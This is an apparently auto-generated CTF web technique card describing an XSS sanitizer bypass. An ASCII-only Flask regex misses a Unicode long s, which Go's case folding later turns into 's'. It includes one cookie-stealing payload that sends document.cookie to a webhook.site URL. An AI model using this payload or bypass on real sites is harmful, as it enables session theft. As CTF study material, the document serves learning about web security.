# CTF Web - Advanced Client-Side Attacks - Unicode Case Folding XSS Bypass (UNbreakable 2026)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5AAC541371E65E58`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side-advanced.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#unicode-case-folding-xss-bypass-unbreakable-2026
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(demolition): Server-side sanitizer (Flask regex <\s*/?\s*script) only matches ASCII. A second processing layer (Go strings.EqualFold) applies Unicode case folding, which canonicalizes ſ (U+017F, Latin Long S) to s.

## Concept

Apply the documented Unicode Case Folding XSS Bypass (UNbreakable 2026) technique when a challenge shows the same pattern.

## Objective

Apply the documented Unicode Case Folding XSS Bypass (UNbreakable 2026) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed.

## Indicators

- (demolition): Server-side sanitizer (Flask regex <\s*/?\s*script) only matches ASCII. A second processing layer (Go strings.EqualFold) applies Unicode case folding, which canonical
- Unicode Case Folding XSS Bypass (UNbreakable 2026)

## Tools

strings

## Phases

### analysis: Recognize Unicode Case Folding XSS Bypass (UNbreakable 2026)

(demolition): Server-side sanitizer (Flask regex <\s*/?\s*script) only matches ASCII. A second processing layer (Go strings.EqualFold) applies Unicode case folding, which canonicalizes ſ (U+017F, Latin Long S) to s.

### exploitation: Unicode Case Folding XSS Bypass (UNbreakable 2026)

Apply the documented unicode case folding xss bypass (unbreakable 2026) technique with challenge-specific parameters and inspect the result.

Documented artifact:
location='https://webhook.site/ID?c='+document.cookie

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side-advanced.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#unicode-case-folding-xss-bypass-unbreakable-2026

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
